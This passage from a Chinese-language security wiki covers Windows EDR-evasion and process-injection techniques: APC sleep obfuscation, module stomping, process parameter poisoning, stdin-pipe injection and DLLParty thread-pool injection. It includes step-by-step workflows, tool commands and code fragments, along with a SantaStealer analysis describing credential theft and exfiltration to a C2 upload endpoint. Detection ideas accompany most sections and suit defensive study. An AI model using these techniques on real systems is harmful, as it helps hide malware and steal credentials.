### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>基于 APC 的替代方案：Kraken Mask

如果计时器队列分派的特征过于明显，则可使用排队 APC，从一个已挂起的辅助线程执行相同的睡眠、加密、伪造和恢复序列：<sup>[[27]](#references)</sup>

- 创建一个以 `NtTestAlert` 为入口点的辅助线程。
- 使用 `NtQueueApcThread` 排入准备好的 `CONTEXT` 帧/APC，并通过 `NtAlertResumeThread` 将其取出执行。
- 将链状态存储在堆上，而不是辅助线程的栈上，以避免耗尽默认的 64 KB 线程栈。
- 使用 `NtSignalAndWaitForSingleObject`，以原子方式发出开始事件信号并阻塞等待。
- 在恢复 TIB/上下文之前挂起主线程（`NtSuspendThread` → 恢复 → `NtResumeThread`），以缩短扫描器可能捕获到栈恢复一半状态的竞争窗口。

这样便以辅助线程/APC 特征替换了 `CreateTimerQueueTimer` + `NtContinue` 特征，同时保留相同的 RC4 混淆和栈伪造目标。

其他检测思路
- 在休眠、等待或 APC 分派前不久调用 `NtSetInformationVirtualMemory` 和 `VmCfgCallTargetInformation`。
- 在 `WaitForSingleObject(Ex)`、`NtWaitForSingleObject`、`NtSignalAndWaitForSingleObject` 或 `ConnectNamedPipe` 调用前后包装 `GetThreadContext`/`SetThreadContext`。
- 调用 `NtQueryInformationThread` 后，直接写入当前线程 TEB/TIB 的栈边界。
- 通过 `NtQueueApcThread`/`NtAlertResumeThread` 链间接调用 `SystemFunction032`、`VirtualProtect` 或恢复节权限的辅助函数。
- 在已签名模块中反复使用短小的 gadget 特征（例如 `FF 23`（`jmp [rbx]`）或 `FF E7`（`jmp rdi`））作为分派跳板。


## <span class="translation-source-anchor" id="precision-module-stomping"></span>精确模块踩踏

模块踩踏会从目标进程中已映射 DLL 的 **`.text` 节执行有效载荷**，而不是分配明显的私有可执行内存，也不加载新的牺牲性 DLL。覆盖目标应当是**已加载、由磁盘支持的映像**，其代码空间足以容纳有效载荷，且不会破坏进程仍需使用的代码路径。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>可靠的目标选择

针对 `uxtheme.dll` 或 `comctl32.dll` 等常见模块进行简单的踩踏并不可靠：远程进程中可能尚未加载该 DLL，而代码区域过小则会导致进程崩溃。更可靠的工作流程是：

1. 枚举目标进程模块，并维护一份**仅包含名称的列表**，列出已加载的 DLL。
2. 先构建载荷，并记录其**精确字节大小**。
3. 扫描磁盘上的候选 DLL，并将 PE 节 **`.text` `Misc_VirtualSize`** 与载荷大小进行比较。这比文件大小更重要，因为它反映了可执行节**映射到内存时**的大小。
4. 解析**导出地址表（EAT）**，并选择一个导出函数 RVA 作为覆盖起始偏移。
5. 计算**影响范围**：如果载荷超过所选函数的边界，就会覆盖内存中紧随其后的相邻导出项。

常见的侦察/选择辅助工具：

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

操作注意事项
- 优先选择远程进程中**已加载**的 DLL，以避免`LoadLibrary`/意外映像加载产生的遥测记录。
- 优先选择目标应用程序很少执行的导出函数，否则在线程创建之前或之后，常规代码路径可能会命中被覆盖的字节。
- 大型植入程序通常需要将 shellcode 的嵌入方式从字符串字面量改为**字节数组/花括号初始化器**，以便在注入器源码中正确表示完整缓冲区。

检测思路
- 将内容远程写入**映像支持的可执行页面**（`MEM_IMAGE`、`PAGE_EXECUTE*`），而不是更常见的私有 RWX/RX 分配区域。
- 导出入口点在内存中的字节与磁盘上对应文件中的字节不再匹配。
- 远程线程或上下文转移从合法 DLL 导出函数内部开始执行，而该函数的首字节刚刚被修改。
- 针对 DLL `.text` 页的可疑 `VirtualProtect(Ex)` / `WriteProcessMemory` 调用序列，后续伴随线程创建。

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>进程参数投毒（P3）

进程参数投毒（P3）是一种**进程注入/规避 EDR**技术，它避开了经典的远程写入路径（`VirtualAllocEx` + `WriteProcessMemory`）。它不是将字节复制到一个已运行的目标进程中，而是利用 Windows **会将选定的 `CreateProcessW` 启动参数复制到子进程中**这一事实，并将其存储在 `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>由 `CreateProcessW` 复制的可投毒载体

有用的载体包括：

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment`（配合 `CREATE_UNICODE_ENVIRONMENT`）→ `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

载体的实际约束：

- `lpCommandLine` 必须指向`CreateProcessW`可写入的**内存**，且长度上限为**32,767 个 Unicode 字符**（包括空终止符）。
- `lpEnvironment` 必须是 Unicode 环境块，由连续的 `NAME=VALUE\0` 字符串组成，并以额外的 `\0` 结束。
- `lpReserved` 官方保留，因此应将 `ShellInfo` 映射视为实现细节，而非稳定、文档化的契约。

这使常规进程创建成为**载荷传输原语**。操作者使用攻击者控制的启动数据创建子进程，并由 Windows 执行跨进程复制。

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>不使用远程写入 API 的远程查找流程

创建子进程后，使用**只读**原语解析已复制的缓冲区：

1. `NtQueryInformationProcess(ProcessBasicInformation)` → 获取 `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. 读取远程 `PEB`
3. 沿着 `PEB.ProcessParameters` 查找
4. 读取 `RTL_USER_PROCESS_PARAMETERS`
5. 使用选定的指针：
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

最简流程：

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>执行已复制的参数缓冲区

复制的参数区域通常是 `RW`，而非可执行区域。常见的 P3 链如下：

1. 正常创建进程（不挂起）
2. 使用 `NtProtectVirtualMemory` / `VirtualProtectEx` 将选定的参数页设为可执行
3. 复用已在 `PROCESS_INFORMATION` 中返回的主线程句柄
4. 使用 `NtSetContextThread` 重定向执行（`CONTEXT_CONTROL`，覆盖 `RIP`）

与经典的线程劫持工作流不同，这**不需要** `SuspendThread` / `ResumeThread`；可以直接更改返回的主线程句柄的上下文。

这可以避开注入检测中常被监控的若干 API：

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- 通常还包括 `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>空字节限制与分阶段 shellcode

这三种载体都是**字符串或类字符串数据**，因此，含有 `0x00` 的原始载荷会在传输过程中被截断。一种实用的变通方法是使用**不含空字节的第一阶段**，在运行时重建常量，然后加载任意的第二阶段。

一个简单的模式是基于 XOR 的常量合成：

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

这样，第一阶段就能构造栈字符串、API 参数、DLL 路径或第二阶段 shellcode 加载器，而无需在传输的参数中嵌入空字节。

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>第一阶段中的基于栈的 API 调用

当第一阶段必须调用 `LoadLibraryA` 等 API 时，可以：

- 将字符串/缓冲区压入目标进程的栈中
- 预留 **32 字节的 x64 影子空间**
- 将 `RCX`、`RDX`、`R8`、`R9` 设置为常量或相对于 `RSP` 的指针
- 在调用前确保 `RSP` **按 16 字节对齐**

随后，第二阶段可以从栈复制到 `PAGE_READWRITE` 内存区域，再通过 `VirtualProtect` 将其改为 `PAGE_EXECUTE_READ`，然后跳转到该区域，从而避免直接分配 RWX 内存。

### <span class="translation-source-anchor" id="detection-ideas"></span>检测思路

作者提到的值得重点关注的迹象：

- `VirtualProtectEx` / `NtProtectVirtualMemory` 将**进程参数页设为可执行**
- 更改保护属性后又调用 `SetThreadContext` / `NtSetContextThread`
- 远程读取 `PEB`，随后读取 `RTL_USER_PROCESS_PARAMETERS`
- 创建进程时，`lpCommandLine`、`lpEnvironment` 或 `STARTUPINFO.lpReserved` 的值异常长或熵很高

### <span class="translation-source-anchor" id="notes"></span>备注

- P3 是一种**跨进程传输技巧**，本身并非完整的执行原语：复制过去的参数仍需更改为可执行权限，并通过某种方式重定向执行。
- 作者曾考虑 `RtlCreateProcessReflection` / Dirty Vanity，但因其内部会调用 `NtWriteVirtualMemory` 和 `NtCreateThreadEx` 等可疑原语而放弃。

如需通过线程描述将载荷传入**现有** Windows 进程，随后劫持等待线程的返回地址，请参阅 [线程名称调用与等待线程劫持](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md)。

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>控制台标准输入管道注入

交互式控制台子进程也可以用作**载荷传输原语**。注入器将子进程的标准输入重定向到管道，并发送标记符，随后发送 shellcode。控制台程序将数据读入自身的私有内存后，注入器会找到该缓冲区，将其设为可执行，并将子线程重定向到该缓冲区。这种方式避开了 `VirtualAllocEx` 和 `WriteProcessMemory`，但它仍然属于进程注入，而非通用的 EDR 绕过方法。<sup>[[41]](#references)</sup>

尽管文中称其为“命名管道”，但参考实现调用的是 `CreatePipe`，创建的是**匿名管道**。Windows 在内部使用具有唯一名称的管道对象来实现匿名管道，但该 PoC 既不会选择 `\\.\pipe\<name>` 路径，也不会调用 `CreateNamedPipe`。它使用默认安全描述符创建可继承句柄，将读句柄放入 `STARTUPINFO.hStdInput`，设置 `STARTF_USESTDHANDLES`，然后在启用句柄继承的情况下启动新的子进程。因此，此 PoC 会启动提供的控制台可执行文件；它不会将管道附加到现有进程。<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>参考工作流程

实现采用以下步骤：<sup>[[41]](#references)</sup>

1. 为子进程的 `STDIN` 和 `STDOUT` 创建匿名管道对。清除两个父进程端句柄的继承属性，并在创建进程后关闭父进程中的子进程端句柄副本。
2. 使用 `CREATE_NEW_CONSOLE` 启动交互式可执行文件，例如 `netsh.exe` 或 `nslookup.exe`。子进程会继承重定向后的标准句柄。
3. 通过父进程端的 `STDIN` 句柄，使用 `WriteFile` 发送完整的二进制 `rawData` 数组。控制台程序会读取这些字节，并在其某个私有已提交内存区域中留存一份副本。
4. 使用 `VirtualQueryEx` 遍历子进程的地址空间，通过 `ReadProcessMemory` 读取候选 `MEM_PRIVATE` 区域，并搜索 `rawData` 开头的标记。
5. 使用 `VirtualProtectEx` 将找到的缓冲区改为 `PAGE_EXECUTE_READWRITE`。
6. 找到主线程并将其挂起，然后使用 `NtSetContextThread` 将 `RIP` 设为 `found_address + 0x19`，再恢复线程运行。

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

提供的实现仅适用于 x64：它会修改 `CONTEXT.Rip`，且嵌入的载荷是 x64 shellcode。`rawData` 以一个 25 字节的标记开头，因此可执行字节从十六进制偏移量 `0x19` 处开始。替换载荷时，请保留这一布局，或者同时更新标记、搜索向量、数组大小和执行偏移量。源代码注释还将 `0x0A`、`0x0D` 和 `0x1A` 列为不允许的字符。此工作流程不会更改子进程的令牌或权限。<sup>[[41]](#references)</sup>

有关小型原生辅助程序和载荷编译模式，请参阅 [Windows C Payloads](windows-local-privilege-escalation/windows-c-payloads.md)。

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>无需 shellcode 的线程池回调 DLL 注入（DLLParty）

DLLParty 对 PoolParty 风格的线程池注入进行改造，使现有目标工作线程调用 `LoadLibraryA`，而不是执行注入的回调存根。它使用的调度原语是排入目标线程池 I/O 完成端口的 `TP_DIRECT` 完成项。这并不会绕过进程权限：PoC 会调用 `OpenProcess(PROCESS_ALL_ACCESS)`，并且需要目标内存可读写，同时需要能够复制工作线程工厂句柄和完成端口句柄。<sup>[[46]](#references)[[47]](#references)</sup>

在 Windows x64 上，工作线程会通过 `RCX`（第一个回调参数）传入一个指向栈上 `TP_CALLBACK_INSTANCE` 的指针。`LoadLibraryA` 会将同一指针解释为 `LPCSTR`。在测试路径中，`TppWorkerThread` 会在 `RSP+0x178` 处构造该指针，而它对该对象的首次常规写入发生在 `RSP+0x1d0` 处。因此，只要以空字符结尾的 DLL 路径能放入这 0x58 字节的前缀，就可以占据实例的起始部分，而不会在调度前被覆盖。这是针对特定构建版本的观察结果，并非 Windows ABI 文档所保证的行为。<sup>[[46]](#references)[[47]](#references)</sup>

参考工作流程如下：<sup>[[46]](#references)[[47]](#references)</sup>

1. 使用 `NtQuerySystemInformation(SystemHandleInformation)` 枚举目标的句柄，并通过查询对象类型来识别 `TpWorkerFactory`。复制一个工作线程工厂句柄，并查询 `WorkerFactoryBasicInformation`；`StartParameter` 给出远程的 `TP_POOL`。跳过 `TotalWorkerCount == 0` 的工厂。
2. 读取 `TP_POOL.CompletionPort`，并遍历池的私有工作线程列表。在测试过的 Windows 10 19045 x64 版本（`ntdll.dll 10.0.19041.4842`）中，列表头位于 `pool+0x60`；每个链接位于 `worker+0x10`，因此回调实例槽位 `worker+0x38` 等于 `link+0x28`。该 PoC 会检查指针对齐、链接互反关系、池归属、非零线程 ID、重复节点以及列表头是否稳定。
3. 将 DLL 路径写入找回的**每个**工作线程槽位，因为任何工作线程都可能取走排队的完成通知。在目标进程的可写内存中放置一个 `TP_DIRECT`，并设置 `Callback = LoadLibraryA`。该 PoC 使用工作线程栈上的 `last_slot-0x500`，而非 `VirtualAllocEx`；这个偏移是实验所得，且不得与活动中的栈数据冲突。
4. 复制目标进程的完成端口句柄，并调用 `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`。远程 `TP_DIRECT` 地址就是完成键。随后，现有工作线程会使用被覆盖的回调实例指针调用 `LoadLibraryA`，加载目标进程已可访问的 DLL。

该 PoC 接受目标 PID（`DLLParty.exe <target_pid>`），并在 `DLLParty.cpp` 中使用硬编码的 DLL 路径；构建 x64 可执行文件前，请设置目标进程可访问的路径。它还将本进程的 `LoadLibraryA` 地址用作远程回调，因此假定该地址在目标进程中有效。代码不会检查路径长度是否超出 0x58 字节的前缀，也不会确认遍历工作线程时是否找到槽位，就直接索引最后一个元素。请针对目标版本重新验证私有偏移、栈布局和可写空间。不使用 `CreateRemoteThreadEx`、shellcode 和 `VirtualAllocEx`，并不意味着消除了跨进程写入或 DLL 加载遥测。<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>SantaStealer：无文件规避与凭据窃取技法

SantaStealer（又名 BluelineStealer）展示了现代信息窃取程序如何在单一工作流中结合 AV 绕过、反分析和凭据窃取。<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>键盘布局门控与沙箱延迟

- 一个配置标志（`anti_cis`）通过 `GetKeyboardLayoutList` 枚举已安装的键盘布局。如果发现西里尔字母键盘布局，样本就会写入一个空的 `CIS` 标记，并在运行窃取模块前终止，从而确保它不会在被排除的地区触发，同时留下可供威胁狩猎的痕迹。

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>分层的 `check_antivm` 逻辑

- 变体 A 遍历进程列表，用自定义滚动校验和计算每个进程名的哈希，并与内嵌的调试器/沙箱黑名单进行比对；它还会对计算机名重复计算校验和，并检查 `C:\analysis` 等工作目录。
- 变体 B 检查系统属性（进程数下限、近期运行时间），调用 `OpenServiceA("VBoxGuest")` 检测 VirtualBox 增强功能，并在休眠前后进行计时检查，以发现单步调试。任何一项检查命中，都会在模块启动前中止。

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>无文件辅助模块 + 双重 ChaCha20 反射式加载

- 主 DLL/EXE 内嵌了一个 Chromium 凭据辅助模块，该模块要么被释放到磁盘，要么通过手动映射加载到内存；无文件模式会自行解析导入项和重定位信息，因此不会写入辅助模块文件。
- 该辅助模块用 ChaCha20 对第二阶段 DLL 加密两次（使用两个 32 字节密钥和两个 12 字节随机数）。经过两轮解密后，它会以反射方式加载该数据块（不调用 `LoadLibrary`），并调用源自 [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption) 的导出函数 `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`。<sup>[[25]](#references)</sup>
- ChromElevator 例程使用直接系统调用进行反射式进程挖空，将代码注入正在运行的 Chromium 浏览器，继承 AppBound Encryption 密钥，并直接从 SQLite 数据库解密密码、Cookie 和信用卡信息，即使 ABE 已加固也能做到。


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>模块化内存集合与分块 HTTP 数据外传

- `create_memory_based_log` 遍历全局 `memory_generators` 函数指针表，并为每个已启用模块（Telegram、Discord、Steam、屏幕截图、文档、浏览器扩展等）创建一个线程。每个线程将结果写入共享缓冲区，并在约 45 秒的等待窗口结束后报告其文件数。
- 完成后，所有内容都使用静态链接的 `miniz` 库压缩为 `%TEMP%\\Log.zip`。随后，`ThreadPayload1` 休眠 15 秒，并通过 HTTP POST 将压缩包分成 10 MB 的数据块流式传输到 `http://<C2>:6767/upload`， 伪造浏览器的 `multipart/form-data` 分隔符（`----WebKitFormBoundary***`）。每个数据块都会添加 `User-Agent: upload`、`auth: <build_id>`、可选的 `w: <campaign_tag>`，最后一个数据块还会附加 `complete: true`，以便 C2 知道数据已全部重组完成。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [高级规避技术：精准模块践踏](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – 博客](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – 调用栈：恶意软件不再享有免费通行证](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – 文档](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – 示例](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – 示例](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – 调用栈欺骗 PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – DarkCloud 窃密程序的新感染链与基于 ConfuserEx 的混淆](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – 你应该信任零信任吗？绕过 Zscaler 的设备状态检查](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – ToolShell 之前：探究 Storm-2603 先前的勒索软件行动](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading：滥用转发导出](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Windows 11 转发导出清单 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – 动态链接库搜索顺序](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – 进程安全性和访问权限](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – EKU 参考 (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – 进程监视器](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [CreateProcessAsPPL 启动器](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium——借助受保护进程轻型（PPL）对抗 EDR](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium——使用文件夹重定向技术打破 Windows Defender 的防护外壳](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft——mklink 命令参考](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research——纯粹表象之下：从 RAT 到构建器，再到编写者](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7——SantaStealer 即将来袭：一款雄心勃勃的新型信息窃取程序](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator——Chrome 应用绑定加密解密](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research——GachiLoader：通过 API 跟踪击败 Node.js 恶意软件](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [睡美人：用 Crystal Palace 让 Adaptix 安然入睡](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost——进程参数投毒](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Cyberdefense——p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [睡美人 II：CFG、CET 与栈欺骗](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ekko 睡眠混淆](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4——GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com——隐藏你的 Dotnet ETW](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com——红队行动中滥用 Chrome 远程桌面：实用指南](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research——BTR Reforged：将 Defender 的修复驱动程序武器化，作为内核操作原语](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY——BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [MDSec Function Peekaboo 配套代码](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec——Function Peekaboo：使用 LLVM 构造自我掩蔽函数](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn——VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT——InjectSetConsole 源代码](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn——CreatePipe 函数](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn——创建具有重定向输入和输出的子进程](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy：使用 WasmForge 重塑 C# 工具](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - 编译 C# / .NET 项目](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [DLLParty 概念验证及源代码](https://github.com/epersic/DLLParty)
- [47] [DLLParty — 滥用线程池内部机制进行无 Shellcode 的 DLL 注入](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [EMBER2024 基准数据集与 thrember 工具](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [使用 EMBER2024 评估红队植入程序](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – 规避基于机器学习的检测](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – 基于 XAML 的 .NET 加载框架 NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – AMSI_RESULT 枚举](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – IAntimalware::Scan 方法](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - 2CLoader 技术分析](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [tprtdll-Injection 概述与导出项清单](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Trusted-twin 自注入 PoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [Trusted-twin 跨进程注入 PoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [ScriptBlock 偷渡研究论文](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [BC-SECURITY ScriptBlock Smuggling PowerShell 概念验证](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [iPurple ScriptBlock Smuggling 技术分析](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
